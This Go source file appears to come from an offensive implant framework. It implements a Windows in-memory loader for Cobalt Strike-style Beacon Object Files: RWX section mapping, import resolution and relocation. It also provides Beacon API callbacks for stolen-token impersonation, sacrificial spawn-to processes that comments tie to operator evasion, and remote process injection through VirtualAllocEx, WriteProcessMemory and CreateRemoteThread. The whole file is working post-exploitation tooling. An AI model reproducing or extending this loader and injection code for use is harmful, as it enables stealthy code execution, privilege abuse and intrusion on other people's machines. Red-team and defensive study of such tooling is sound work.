package bof

import (
	"encoding/binary"
	"fmt"
	"math"
	"strings"
	"sync"
	"syscall"
	"unsafe"
)

// LoaderActive reports that the in-memory COFF BOF object loader is compiled in
// (this file builds only on Windows). See loader_other.go for the false case
// and how callers use it to degrade gracefully.
const LoaderActive = true

var (
	kernel32          = syscall.NewLazyDLL("kernel32.dll")
	pVirtualAlloc     = kernel32.NewProc("VirtualAlloc")
	pVirtualFree      = kernel32.NewProc("VirtualFree")
	pVirtualProtect   = kernel32.NewProc("VirtualProtect")
	pLoadLibraryA     = kernel32.NewProc("LoadLibraryA")
	pGetProcAddress   = kernel32.NewProc("GetProcAddress")
	pGetModuleHandleA = kernel32.NewProc("GetModuleHandleA")
	pFreeLibrary      = kernel32.NewProc("FreeLibrary")

	// Remote-injection primitives for BeaconInjectProcess (Sprint 2.4).
	pOpenProcess        = kernel32.NewProc("OpenProcess")
	pVirtualAllocEx     = kernel32.NewProc("VirtualAllocEx")
	pWriteProcessMemory = kernel32.NewProc("WriteProcessMemory")
	pCreateRemoteThread = kernel32.NewProc("CreateRemoteThread")

	// Token/privilege primitives for BeaconUseToken/RevertToken/IsAdmin (Sprint 2.4).
	advapi32                  = syscall.NewLazyDLL("advapi32.dll")
	pImpersonateLoggedOnUser  = advapi32.NewProc("ImpersonateLoggedOnUser")
	pRevertToSelf             = advapi32.NewProc("RevertToSelf")
	pAllocateAndInitializeSid = advapi32.NewProc("AllocateAndInitializeSid")
	pCheckTokenMembership     = advapi32.NewProc("CheckTokenMembership")
	pFreeSid                  = advapi32.NewProc("FreeSid")
)

// SpawnTo64 / SpawnTo32 are the sacrificial processes BeaconGetSpawnTo hands to
// fork&run BOFs, overridable by an operator evasion profile (blueprint Sprint
// 2.4). The default is rundll32.exe for BOTH architectures — the classic,
// reliable fork&run target. The blueprint sketch suggested svchost.exe for x64,
// but svchost expects service-group arguments (`-k ...`) and a bare spawn into
// it commonly fails or looks anomalous, so rundll32 is the safer functional
// default; operators wanting svchost can set SpawnTo64 explicitly.
var (
	SpawnTo64 = `C:\Windows\System32\rundll32.exe`
	SpawnTo32 = `C:\Windows\SysWOW64\rundll32.exe`
)

// Process-access rights and memory constants for remote injection.
const (
	procVMOperation      = 0x0008
	procVMRead           = 0x0010
	procVMWrite          = 0x0020
	procCreateThread     = 0x0002
	procQueryInformation = 0x0400
	procAccessInject     = procCreateThread | procVMOperation | procVMRead | procVMWrite | procQueryInformation
)

const (
	memCommit  = 0x1000
	memReserve = 0x2000
	memRelease = 0x8000

	pageRW  = 0x04
	pageRX  = 0x20
	pageRWX = 0x40
)

// beaconCallbacks holds syscall.NewCallbackCDecl pointers for the Beacon API
// so BOFs can call them through the import table.
var beaconCallbacks struct {
	once sync.Once
	fns  map[uint32]uintptr
}

func initBeaconCallbacks() {
	beaconCallbacks.once.Do(func() {
		beaconCallbacks.fns = map[uint32]uintptr{
			0xf399e2a0: syscall.NewCallbackCDecl(cbDataParse),      // BeaconDataParse
			0x3b3b237a: syscall.NewCallbackCDecl(cbDataInt),        // BeaconDataInt
			0x1c1a2ee1: syscall.NewCallbackCDecl(cbDataShort),      // BeaconDataShort
			0x9d43f5d1: syscall.NewCallbackCDecl(cbDataLength),     // BeaconDataLength
			0xbbf350c2: syscall.NewCallbackCDecl(cbDataExtract),    // BeaconDataExtract
			0x0b760976: syscall.NewCallbackCDecl(cbPrintf),         // BeaconPrintf
			0xa5575830: syscall.NewCallbackCDecl(cbOutput),         // BeaconOutput
			0x9a7eb077: syscall.NewCallbackCDecl(cbFormatAlloc),    // BeaconFormatAlloc
			0x7bfda659: syscall.NewCallbackCDecl(cbFormatReset),    // BeaconFormatReset
			0xa44b95f4: syscall.NewCallbackCDecl(cbFormatFree),     // BeaconFormatFree
			0xa92fffe2: syscall.NewCallbackCDecl(cbFormatAppend),   // BeaconFormatAppend
			0x5ec34a75: syscall.NewCallbackCDecl(cbFormatPrintf),   // BeaconFormatPrintf
			0xcd760eee: syscall.NewCallbackCDecl(cbFormatToString), // BeaconFormatToString
			0xf037f8b7: syscall.NewCallbackCDecl(cbFormatInt),      // BeaconFormatInt
			0xc7b994c5: syscall.NewCallbackCDecl(cbUseToken),       // BeaconUseToken
			0x2bcccfdc: syscall.NewCallbackCDecl(cbRevertToken),    // BeaconRevertToken
			0xd0c500b8: syscall.NewCallbackCDecl(cbIsAdmin),        // BeaconIsAdmin
			0xaa1cca43: syscall.NewCallbackCDecl(cbGetSpawnTo),     // BeaconGetSpawnTo
			0x383c06bc: syscall.NewCallbackCDecl(cbCleanupProcess), // BeaconCleanupProcess
			0x4e732f0d: syscall.NewCallbackCDecl(cbInjectProcess),  // BeaconInjectProcess
			0xa2af2403: syscall.NewCallbackCDecl(cbWiden),          // toWideChar
		}
	})
}

// beaconCallbackByHash is the one accessor the resolver and the tests share, so
// the three platform tables (a once-guarded struct here, a plain map elsewhere)
// stay behind a single shape.
func beaconCallbackByHash(h uint32) (uintptr, bool) {
	initBeaconCallbacks()
	ptr, ok := beaconCallbacks.fns[h]
	return ptr, ok
}

// beaconCallbackHashes lets a test walk the table without being able to read a
// name out of it, which is what bounds the staleness of keeping the names in a
// test-only copy.
func beaconCallbackHashes() []uint32 {
	initBeaconCallbacks()
	out := make([]uint32, 0, len(beaconCallbacks.fns))
	for h := range beaconCallbacks.fns {
		out = append(out, h)
	}
	return out
}

// Run parses and executes a COFF/BOF in memory. entryPoint defaults to "go".
func Run(coffData []byte, entryPoint string, args []byte) Result {
	return RunNamed("bof", coffData, entryPoint, args)
}

// RunNamed is Run with a label for the execution slot. Windows previously did
// not serialize at all, so two concurrent BOFs shared one global Beacon output
// buffer and one data parser — their output interleaved and their arguments
// crossed. It serializes now, like the ELF and Mach-O loaders.
func RunNamed(name string, coffData []byte, entryPoint string, args []byte) Result {
	release, slotErr := acquireSlot(name, SlotWait)
	if slotErr != nil {
		return Result{Err: slotErr}
	}
	defer release()

	if entryPoint == "" {
		entryPoint = defaultEntryPoint
	}
	ResetOutput()
	initBeaconCallbacks()

	coff, err := Parse(coffData)
	if err != nil {
		return Result{Err: fmt.Errorf("parse COFF: %w", err)}
	}

	sectionMem := make([]uintptr, len(coff.Sections))
	sectionSizes := make([]uint32, len(coff.Sections))
	defer func() {
		for _, addr := range sectionMem {
			if addr != 0 {
				pVirtualFree.Call(addr, 0, memRelease)
			}
		}
	}()

	var totalRelocs int
	for i := range coff.Sections {
		s := &coff.Sections[i]
		totalRelocs += int(s.NumberOfRelocations)
		size := s.SizeOfRawData
		if size == 0 {
			size = 64
		}
		addr, _, _ := pVirtualAlloc.Call(0, uintptr(size), memCommit|memReserve, pageRWX)
		if addr == 0 {
			return Result{Err: fmt.Errorf("VirtualAlloc for section %d failed", i)}
		}
		sectionMem[i] = addr
		sectionSizes[i] = size

		data := coff.SectionData(s)
		if len(data) > 0 {
			copy(unsafe.Slice((*byte)(unsafe.Pointer(addr)), size), data)
		}
	}

	// Function mapping (GOT) for imported symbols
	gotAddr, _, _ := pVirtualAlloc.Call(0, uintptr(totalRelocs*8+8), memCommit|memReserve, pageRWX)
	if gotAddr == 0 {
		return Result{Err: fmt.Errorf("VirtualAlloc for GOT failed")}
	}
	defer pVirtualFree.Call(gotAddr, 0, memRelease)
	gotCount := 0

	for i := range coff.Sections {
		s := &coff.Sections[i]
		relocs := coff.SectionRelocations(s)
		for _, rel := range relocs {
			sym := &coff.Symbols[rel.SymbolTableIndex]
			symName := coff.SymbolName(sym)

			var funcPtr uintptr

			if sym.IsDefined() {
				secIdx := sym.SectionNumber - 1
				if int(secIdx) >= len(sectionMem) {
					return Result{Err: fmt.Errorf("symbol %s references invalid section %d", symName, secIdx)}
				}
				funcPtr = sectionMem[secIdx] + uintptr(sym.Value)
			} else if sym.IsExternal() && sym.Value == 0 {
				funcPtr = resolveImport(symName)
				if funcPtr == 0 {
					return Result{Err: fmt.Errorf("unresolved symbol: %s", symName)}
				}
				// Store in GOT and point to the GOT entry
				gotEntry := gotAddr + uintptr(gotCount*8)
				*(*uintptr)(unsafe.Pointer(gotEntry)) = funcPtr
				funcPtr = gotEntry
				gotCount++
			} else {
				return Result{Err: fmt.Errorf("undefined symbol: %s", symName)}
			}

			if err := applyRelocation(coff, sectionMem, i, rel, funcPtr, sym); err != nil {
				return Result{Err: fmt.Errorf("relocation for %s: %w", symName, err)}
			}
		}
	}

	// Set proper memory protections
	for i := range coff.Sections {
		s := &coff.Sections[i]
		prot := pageRW
		if s.Characteristics&IMAGE_SCN_MEM_EXECUTE != 0 {
			prot = pageRX
		}
		var oldProt uint32
		pVirtualProtect.Call(sectionMem[i], uintptr(sectionSizes[i]), uintptr(prot), uintptr(unsafe.Pointer(&oldProt)))
	}

	// Find entry point
	entryName := entryPoint
	if coff.Header.Machine == IMAGE_FILE_MACHINE_I386 {
		entryName = "_" + entryPoint
	}

	var entryAddr uintptr
	for idx := range coff.Symbols {
		sym := &coff.Symbols[idx]
		if coff.SymbolName(sym) == entryName && sym.IsDefined() {
			secIdx := sym.SectionNumber - 1
			entryAddr = sectionMem[secIdx] + uintptr(sym.Value)
			break
		}
	}
	if entryAddr == 0 {
		return Result{Err: fmt.Errorf("entry point %q not found", entryPoint)}
	}

	// Call the BOF entry: void go(char* args, int argsLen)
	var argsPtr uintptr
	var argsLen uintptr
	if len(args) > 0 {
		argsPtr = uintptr(unsafe.Pointer(&args[0]))
		argsLen = uintptr(len(args))
	}

	syscall.SyscallN(entryAddr, argsPtr, argsLen)

	return Result{Output: GetOutput()}
}

func resolveImport(symName string) uintptr {
	prefix := "__imp_"
	if !strings.HasPrefix(symName, prefix) {
		if symName == "__C_specific_handler" {
			addr, _, _ := pGetProcAddress.Call(
				mustGetModule("kernel32.dll"),
				uintptr(unsafe.Pointer(syscall.StringBytePtr("__C_specific_handler"))),
			)
			return addr
		}
		return 0
	}

	funcName := symName[len(prefix):]

	// Check Beacon API callbacks. The table is keyed by the FNV-1a/32 hash of
	// the name, so this is a lookup rather than the linear name comparison it
	// used to be.
	//
	// Deliberately an EXACT lookup, not beaconSymCandidates: x64 COFF does not
	// prefix C symbols with an underscore, so the old code compared exactly and
	// this keeps that. The candidate fallback exists for Mach-O, and adding it
	// here would change which names resolve on Windows.
	if ptr, ok := beaconCallbackByHash(beaconSymHash(funcName)); ok {
		return ptr
	}

	// Check well-known Windows functions we expose directly
	switch funcName {
	case "LoadLibraryA":
		return pLoadLibraryA.Addr()
	case "GetProcAddress":
		return pGetProcAddress.Addr()
	case "GetModuleHandleA":
		return pGetModuleHandleA.Addr()
	case "FreeLibrary":
		return pFreeLibrary.Addr()
	}

	// Parse DLL$Function format
	parts := strings.SplitN(funcName, "$", 2)
	if len(parts) != 2 {
		return 0
	}
	libName := parts[0]
	fnName := strings.SplitN(parts[1], "@", 2)[0] // strip @ordinal if present

	hMod := mustLoadLibrary(libName)
	if hMod == 0 {
		return 0
	}

	addr, _, _ := pGetProcAddress.Call(hMod, uintptr(unsafe.Pointer(syscall.StringBytePtr(fnName))))
	return addr
}

func mustGetModule(name string) uintptr {
	h, _, _ := pGetModuleHandleA.Call(uintptr(unsafe.Pointer(syscall.StringBytePtr(name))))
	return h
}

func mustLoadLibrary(name string) uintptr {
	h, _, _ := pLoadLibraryA.Call(uintptr(unsafe.Pointer(syscall.StringBytePtr(name))))
	return h
}

func applyRelocation(coff *COFF, sectionMem []uintptr, secIdx int, rel Relocation, funcPtr uintptr, sym *Symbol) error {
	base := sectionMem[secIdx]
	target := base + uintptr(rel.VirtualAddress)

	switch coff.Header.Machine {
	case IMAGE_FILE_MACHINE_AMD64:
		return applyAMD64Relocation(coff, sectionMem, secIdx, rel, funcPtr, sym, target)
	case IMAGE_FILE_MACHINE_I386:
		return applyI386Relocation(rel, funcPtr, target)
	}
	return fmt.Errorf("unsupported machine: 0x%x", coff.Header.Machine)
}

func applyAMD64Relocation(coff *COFF, sectionMem []uintptr, secIdx int, rel Relocation, funcPtr uintptr, sym *Symbol, target uintptr) error {
	switch rel.Type {
	case IMAGE_REL_AMD64_ADDR64:
		val := *(*uint64)(unsafe.Pointer(target))
		val += uint64(funcPtr)
		*(*uint64)(unsafe.Pointer(target)) = val

	case IMAGE_REL_AMD64_ADDR32NB:
		if sym.IsDefined() {
			symSecIdx := sym.SectionNumber - 1
			srcAddr := sectionMem[symSecIdx]
			existing := *(*int32)(unsafe.Pointer(target))
			diff := int64(srcAddr) + int64(existing) - int64(target+4)
			diff += int64(sym.Value)
			if diff > math.MaxInt32 || diff < math.MinInt32 {
				return fmt.Errorf("ADDR32NB relocation overflow")
			}
			*(*int32)(unsafe.Pointer(target)) = int32(diff)
		}

	case IMAGE_REL_AMD64_REL32, IMAGE_REL_AMD64_REL32_1, IMAGE_REL_AMD64_REL32_2,
		IMAGE_REL_AMD64_REL32_3, IMAGE_REL_AMD64_REL32_4, IMAGE_REL_AMD64_REL32_5:
		addend := int64(rel.Type - IMAGE_REL_AMD64_REL32)
		existing := *(*int32)(unsafe.Pointer(target))
		diff := int64(funcPtr) - int64(target+4+uintptr(addend)) + int64(existing)
		if diff > math.MaxInt32 || diff < math.MinInt32 {
			return fmt.Errorf("REL32 relocation overflow (distance: %d)", diff)
		}
		*(*int32)(unsafe.Pointer(target)) = int32(diff)

	default:
		return fmt.Errorf("unsupported AMD64 relocation type: 0x%x", rel.Type)
	}
	return nil
}

func applyI386Relocation(rel Relocation, funcPtr uintptr, target uintptr) error {
	switch rel.Type {
	case IMAGE_REL_I386_DIR32:
		existing := *(*uint32)(unsafe.Pointer(target))
		*(*uint32)(unsafe.Pointer(target)) = existing + uint32(funcPtr)

	case IMAGE_REL_I386_REL32:
		existing := *(*int32)(unsafe.Pointer(target))
		diff := int64(funcPtr) - int64(target+4) + int64(existing)
		*(*int32)(unsafe.Pointer(target)) = int32(diff)

	default:
		return fmt.Errorf("unsupported i386 relocation type: 0x%x", rel.Type)
	}
	return nil
}

// --- Beacon API callback implementations ---
// These are called by BOF code through the import table.
// x64 Windows calling convention: RCX, RDX, R8, R9, then stack.

// datap layout in memory (matches C struct):
//
//	char* original  (8 bytes on x64)
//	char* buffer    (8 bytes)
//	int   length    (4 bytes)
//	int   size      (4 bytes)
//
// Total: 24 bytes on x64

func cbDataParse(parserPtr, bufferPtr, size uintptr) uintptr {
	if parserPtr == 0 || bufferPtr == 0 {
		return 0
	}
	// original = buffer
	*(*uintptr)(unsafe.Pointer(parserPtr)) = bufferPtr
	// buffer = buffer + 4
	*(*uintptr)(unsafe.Pointer(parserPtr + 8)) = bufferPtr + 4
	// length = size - 4
	*(*int32)(unsafe.Pointer(parserPtr + 16)) = int32(size) - 4
	// size = size - 4
	*(*int32)(unsafe.Pointer(parserPtr + 20)) = int32(size) - 4
	return 0
}

func cbDataInt(parserPtr uintptr) uintptr {
	if parserPtr == 0 {
		return 0
	}
	bufPtr := *(*uintptr)(unsafe.Pointer(parserPtr + 8))
	length := *(*int32)(unsafe.Pointer(parserPtr + 16))
	if length < 4 {
		return 0
	}
	val := *(*int32)(unsafe.Pointer(bufPtr))
	*(*uintptr)(unsafe.Pointer(parserPtr + 8)) = bufPtr + 4
	*(*int32)(unsafe.Pointer(parserPtr + 16)) = length - 4
	return uintptr(val)
}

func cbDataShort(parserPtr uintptr) uintptr {
	if parserPtr == 0 {
		return 0
	}
	bufPtr := *(*uintptr)(unsafe.Pointer(parserPtr + 8))
	length := *(*int32)(unsafe.Pointer(parserPtr + 16))
	if length < 2 {
		return 0
	}
	val := *(*int16)(unsafe.Pointer(bufPtr))
	*(*uintptr)(unsafe.Pointer(parserPtr + 8)) = bufPtr + 2
	*(*int32)(unsafe.Pointer(parserPtr + 16)) = length - 2
	return uintptr(val)
}

func cbDataLength(parserPtr uintptr) uintptr {
	if parserPtr == 0 {
		return 0
	}
	return uintptr(*(*int32)(unsafe.Pointer(parserPtr + 16)))
}

func cbDataExtract(parserPtr, sizeOutPtr uintptr) uintptr {
	if parserPtr == 0 {
		return 0
	}
	bufPtr := *(*uintptr)(unsafe.Pointer(parserPtr + 8))
	length := *(*int32)(unsafe.Pointer(parserPtr + 16))
	if length < 4 {
		return 0
	}
	blobLen := *(*int32)(unsafe.Pointer(bufPtr))
	bufPtr += 4
	outData := bufPtr

	*(*uintptr)(unsafe.Pointer(parserPtr + 8)) = bufPtr + uintptr(blobLen)
	*(*int32)(unsafe.Pointer(parserPtr + 16)) = length - 4 - blobLen

	if sizeOutPtr != 0 {
		*(*int32)(unsafe.Pointer(sizeOutPtr)) = blobLen
	}
	return outData
}

func cbPrintf(typ, fmtPtr, a1, a2, a3, a4, a5, a6, a7, a8 uintptr) uintptr {
	if fmtPtr == 0 {
		return 0
	}
	fmtStr := goString(fmtPtr)
	result := simpleFormat(fmtStr, a1, a2, a3, a4, a5, a6, a7, a8)
	appendOutputString(result)
	return 0
}

func cbOutput(typ, dataPtr, dataLen uintptr) uintptr {
	if dataPtr == 0 || dataLen == 0 {
		return 0
	}
	buf := unsafe.Slice((*byte)(unsafe.Pointer(dataPtr)), dataLen)
	appendOutput(buf)
	return 0
}

func cbFormatAlloc(fmtPtr, maxSz uintptr) uintptr {
	if fmtPtr == 0 {
		return 0
	}
	buf, _, _ := pVirtualAlloc.Call(0, maxSz, memCommit|memReserve, pageRW)
	*(*uintptr)(unsafe.Pointer(fmtPtr)) = buf             // original
	*(*uintptr)(unsafe.Pointer(fmtPtr + 8)) = buf         // buffer
	*(*int32)(unsafe.Pointer(fmtPtr + 16)) = 0            // length
	*(*int32)(unsafe.Pointer(fmtPtr + 20)) = int32(maxSz) // size
	return 0
}

func cbFormatReset(fmtPtr uintptr) uintptr {
	if fmtPtr == 0 {
		return 0
	}
	orig := *(*uintptr)(unsafe.Pointer(fmtPtr))
	size := *(*int32)(unsafe.Pointer(fmtPtr + 20))
	for i := 0; i < int(size); i++ {
		*(*byte)(unsafe.Pointer(orig + uintptr(i))) = 0
	}
	*(*uintptr)(unsafe.Pointer(fmtPtr + 8)) = orig
	*(*int32)(unsafe.Pointer(fmtPtr + 16)) = size
	return 0
}

func cbFormatFree(fmtPtr uintptr) uintptr {
	if fmtPtr == 0 {
		return 0
	}
	orig := *(*uintptr)(unsafe.Pointer(fmtPtr))
	if orig != 0 {
		pVirtualFree.Call(orig, 0, memRelease)
	}
	*(*uintptr)(unsafe.Pointer(fmtPtr)) = 0
	*(*uintptr)(unsafe.Pointer(fmtPtr + 8)) = 0
	*(*int32)(unsafe.Pointer(fmtPtr + 16)) = 0
	*(*int32)(unsafe.Pointer(fmtPtr + 20)) = 0
	return 0
}

func cbFormatAppend(fmtPtr, textPtr, textLen uintptr) uintptr {
	if fmtPtr == 0 || textPtr == 0 {
		return 0
	}
	bufPtr := *(*uintptr)(unsafe.Pointer(fmtPtr + 8))
	src := unsafe.Slice((*byte)(unsafe.Pointer(textPtr)), textLen)
	dst := unsafe.Slice((*byte)(unsafe.Pointer(bufPtr)), textLen)
	copy(dst, src)
	*(*uintptr)(unsafe.Pointer(fmtPtr + 8)) = bufPtr + textLen
	*(*int32)(unsafe.Pointer(fmtPtr + 16)) += int32(textLen)
	return 0
}

func cbFormatPrintf(fmtPtr, fmtStrPtr, a1, a2, a3, a4, a5, a6, a7, a8 uintptr) uintptr {
	if fmtPtr == 0 || fmtStrPtr == 0 {
		return 0
	}
	fmtStr := goString(fmtStrPtr)
	result := simpleFormat(fmtStr, a1, a2, a3, a4, a5, a6, a7, a8)
	bResult := []byte(result)
	bufPtr := *(*uintptr)(unsafe.Pointer(fmtPtr + 8))
	dst := unsafe.Slice((*byte)(unsafe.Pointer(bufPtr)), len(bResult))
	copy(dst, bResult)
	*(*uintptr)(unsafe.Pointer(fmtPtr + 8)) = bufPtr + uintptr(len(bResult))
	*(*int32)(unsafe.Pointer(fmtPtr + 16)) += int32(len(bResult))
	return 0
}

func cbFormatToString(fmtPtr, sizePtr uintptr) uintptr {
	if fmtPtr == 0 {
		return 0
	}
	if sizePtr != 0 {
		*(*int32)(unsafe.Pointer(sizePtr)) = *(*int32)(unsafe.Pointer(fmtPtr + 16))
	}
	return *(*uintptr)(unsafe.Pointer(fmtPtr))
}

func cbFormatInt(fmtPtr, value uintptr) uintptr {
	if fmtPtr == 0 {
		return 0
	}
	bufPtr := *(*uintptr)(unsafe.Pointer(fmtPtr + 8))
	v := uint32(value)
	var b [4]byte
	b[0] = byte(v >> 24)
	b[1] = byte(v >> 16)
	b[2] = byte(v >> 8)
	b[3] = byte(v)
	dst := unsafe.Slice((*byte)(unsafe.Pointer(bufPtr)), 4)
	copy(dst, b[:])
	*(*uintptr)(unsafe.Pointer(fmtPtr + 8)) = bufPtr + 4
	*(*int32)(unsafe.Pointer(fmtPtr + 16)) += 4
	return 0
}

// cbUseToken impersonates the supplied access token on the calling thread
// (Sprint 2.4). Real implementation via ImpersonateLoggedOnUser — the previous
// stub returned success without impersonating, so token-stealing BOFs silently
// ran as the original identity. Returns 1 on success, 0 on failure (matching the
// Beacon BOOL contract).
func cbUseToken(token uintptr) uintptr {
	if token == 0 {
		return 0
	}
	r, _, _ := pImpersonateLoggedOnUser.Call(token)
	if r == 0 {
		return 0
	}
	return 1
}

// cbRevertToken drops any impersonation on the calling thread (Sprint 2.4),
// via RevertToSelf. The previous stub was a no-op, leaving a stolen token active.
func cbRevertToken() uintptr {
	pRevertToSelf.Call()
	return 0
}

// cbIsAdmin reports whether the current token is a member of the built-in
// Administrators group (Sprint 2.4). The previous stub always returned 0, so
// privilege-gated BOFs wrongly believed they were unprivileged.
func cbIsAdmin() uintptr {
	// SECURITY_NT_AUTHORITY = S-1-5; BUILTIN\Administrators = S-1-5-32-544.
	ntAuthority := [6]byte{0, 0, 0, 0, 0, 5}
	const (
		securityBuiltinDomainRID = 0x20
		domainAliasRIDAdmins     = 0x220
	)
	var sid uintptr
	r, _, _ := pAllocateAndInitializeSid.Call(
		uintptr(unsafe.Pointer(&ntAuthority[0])),
		2, // nSubAuthorityCount
		securityBuiltinDomainRID,
		domainAliasRIDAdmins,
		0, 0, 0, 0, 0, 0,
		uintptr(unsafe.Pointer(&sid)),
	)
	if r == 0 || sid == 0 {
		return 0
	}
	defer pFreeSid.Call(sid)

	var isMember int32
	// TokenHandle=0 → the calling thread's effective token.
	rc, _, _ := pCheckTokenMembership.Call(0, sid, uintptr(unsafe.Pointer(&isMember)))
	if rc == 0 || isMember == 0 {
		return 0
	}
	return 1
}

func cbGetSpawnTo(x86, bufPtr, length uintptr) uintptr {
	path := SpawnTo64
	if x86 != 0 {
		path = SpawnTo32
	}
	if int(length) < len(path) {
		return 0
	}
	dst := unsafe.Slice((*byte)(unsafe.Pointer(bufPtr)), len(path))
	copy(dst, []byte(path))
	return 0
}

// cbInjectProcess implements BeaconInjectProcess (Sprint 2.4): allocate a
// RWX region in the target process, write the payload, and start a remote thread
// at payload+offset. The optional arg buffer is written to its own remote
// allocation and passed as the thread parameter. The Beacon signature is:
//
//	void BeaconInjectProcess(HANDLE hProc, int pid, char *payload, int p_len,
//	                         int p_offset, char *arg, int a_len);
//
// If hProc is null but a pid is given we open the process ourselves (and close
// that handle after). Returns 0 (the callback is void; the return is ignored).
func cbInjectProcess(hProc, pid, payload, pLen, pOffset, arg, aLen uintptr) uintptr {
	if payload == 0 || int(pLen) <= 0 {
		return 0
	}

	opened := false
	if hProc == 0 {
		if pid == 0 {
			return 0
		}
		h, _, _ := pOpenProcess.Call(uintptr(procAccessInject), 0, pid)
		if h == 0 {
			return 0
		}
		hProc = h
		opened = true
	}
	if opened {
		defer syscall.CloseHandle(syscall.Handle(hProc))
	}

	// Allocate + write the payload.
	remoteBase, _, _ := pVirtualAllocEx.Call(hProc, 0, pLen,
		uintptr(memCommit|memReserve), uintptr(pageRWX))
	if remoteBase == 0 {
		return 0
	}
	var written uintptr
	if r, _, _ := pWriteProcessMemory.Call(hProc, remoteBase, payload, pLen,
		uintptr(unsafe.Pointer(&written))); r == 0 {
		return 0
	}

	// Optional argument buffer → its own remote allocation, passed as lpParameter.
	var remoteArg uintptr
	if arg != 0 && int(aLen) > 0 {
		remoteArg, _, _ = pVirtualAllocEx.Call(hProc, 0, aLen,
			uintptr(memCommit|memReserve), uintptr(pageRW))
		if remoteArg != 0 {
			var w uintptr
			pWriteProcessMemory.Call(hProc, remoteArg, arg, aLen,
				uintptr(unsafe.Pointer(&w)))
		}
	}

	start := remoteBase + pOffset
	hThread, _, _ := pCreateRemoteThread.Call(hProc, 0, 0, start, remoteArg, 0, 0)
	if hThread != 0 {
		syscall.CloseHandle(syscall.Handle(hThread))
	}
	return 0
}

func cbCleanupProcess(pInfoPtr uintptr) uintptr {
	if pInfoPtr == 0 {
		return 0
	}
	hThread := *(*syscall.Handle)(unsafe.Pointer(pInfoPtr + 4))
	hProcess := *(*syscall.Handle)(unsafe.Pointer(pInfoPtr))
	if hThread != 0 {
		syscall.CloseHandle(hThread)
	}
	if hProcess != 0 {
		syscall.CloseHandle(hProcess)
	}
	return 0
}

func cbWiden(srcPtr, dstPtr, maxBytes uintptr) uintptr {
	if srcPtr == 0 || dstPtr == 0 || maxBytes < 2 {
		return 0
	}
	src := goString(srcPtr)
	utf16 := syscall.StringToUTF16(src)
	maxChars := int(maxBytes) / 2
	if len(utf16) > maxChars {
		utf16 = utf16[:maxChars]
	}
	dst := unsafe.Slice((*uint16)(unsafe.Pointer(dstPtr)), len(utf16))
	copy(dst, utf16)
	return 1
}

// goString reads a null-terminated C string from memory
func goString(ptr uintptr) string {
	if ptr == 0 {
		return ""
	}
	var buf []byte
	for i := uintptr(0); ; i++ {
		b := *(*byte)(unsafe.Pointer(ptr + i))
		if b == 0 {
			break
		}
		buf = append(buf, b)
		if i > 4096 {
			break
		}
	}
	return string(buf)
}

// simpleFormat handles basic printf-style formatting for BeaconPrintf/BeaconFormatPrintf.
// Supports: %s, %d, %i, %u, %x, %X, %p, %ld, %lu, %lx, %lX, %lld, %llu, %llx, %llX, %%
func simpleFormat(format string, args ...uintptr) string {
	var b strings.Builder
	argIdx := 0

	getArg := func() uintptr {
		if argIdx < len(args) {
			v := args[argIdx]
			argIdx++
			return v
		}
		return 0
	}

	i := 0
	for i < len(format) {
		if format[i] != '%' {
			b.WriteByte(format[i])
			i++
			continue
		}
		i++
		if i >= len(format) {
			break
		}

		// Handle %%
		if format[i] == '%' {
			b.WriteByte('%')
			i++
			continue
		}

		// Skip flags: -, +, 0, space, #
		for i < len(format) && (format[i] == '-' || format[i] == '+' || format[i] == '0' || format[i] == ' ' || format[i] == '#') {
			i++
		}
		// Skip width
		for i < len(format) && format[i] >= '0' && format[i] <= '9' {
			i++
		}
		// Skip precision
		if i < len(format) && format[i] == '.' {
			i++
			for i < len(format) && format[i] >= '0' && format[i] <= '9' {
				i++
			}
		}
		// Length modifier
		isLong := false
		isLongLong := false
		for i < len(format) && (format[i] == 'l' || format[i] == 'h' || format[i] == 'z') {
			if format[i] == 'l' {
				if isLong {
					isLongLong = true
				}
				isLong = true
			}
			i++
		}

		if i >= len(format) {
			break
		}

		spec := format[i]
		i++
		v := getArg()
		_ = isLongLong

		switch spec {
		case 's':
			b.WriteString(goString(v))
		case 'd', 'i':
			// LLP64 (the Windows BOF target, x86_64-windows-gnu): `int`/`long`
			// are 32-bit, only `long long` is 64-bit. A 32-bit arg occupies an
			// 8-byte slot whose upper half is undefined, so widths MUST match the
			// spec or that garbage leaks (e.g. `%lu` printing a huge number).
			if isLongLong {
				b.WriteString(fmt.Sprintf("%d", int64(v)))
			} else {
				b.WriteString(fmt.Sprintf("%d", int32(uint32(v))))
			}
		case 'u':
			if isLongLong {
				b.WriteString(fmt.Sprintf("%d", uint64(v)))
			} else {
				b.WriteString(fmt.Sprintf("%d", uint32(v)))
			}
		case 'x':
			if isLongLong {
				b.WriteString(fmt.Sprintf("%x", uint64(v)))
			} else {
				b.WriteString(fmt.Sprintf("%x", uint32(v)))
			}
		case 'X':
			if isLongLong {
				b.WriteString(fmt.Sprintf("%X", uint64(v)))
			} else {
				b.WriteString(fmt.Sprintf("%X", uint32(v)))
			}
		case 'p':
			b.WriteString(fmt.Sprintf("0x%x", v))
		case 'c':
			b.WriteByte(byte(v))
		case 'S': // wide string (%S or %ls)
			b.WriteString(goWideString(v))
		default:
			b.WriteByte('%')
			b.WriteByte(spec)
		}
	}
	return b.String()
}

func goWideString(ptr uintptr) string {
	if ptr == 0 {
		return ""
	}
	var chars []uint16
	for i := uintptr(0); ; i += 2 {
		ch := *(*uint16)(unsafe.Pointer(ptr + i))
		if ch == 0 {
			break
		}
		chars = append(chars, ch)
		if i > 8192 {
			break
		}
	}
	return syscall.UTF16ToString(chars)
}

// PackBeaconArgs packs arguments in Cobalt Strike's Beacon format:
// 4-byte total length prefix, then each arg is length-prefixed.
func PackBeaconArgs(rawArgs []byte) []byte {
	if len(rawArgs) == 0 {
		var empty [4]byte
		return empty[:]
	}
	totalLen := len(rawArgs)
	result := make([]byte, 4+totalLen)
	binary.LittleEndian.PutUint32(result, uint32(totalLen))
	copy(result[4:], rawArgs)
	return result
}
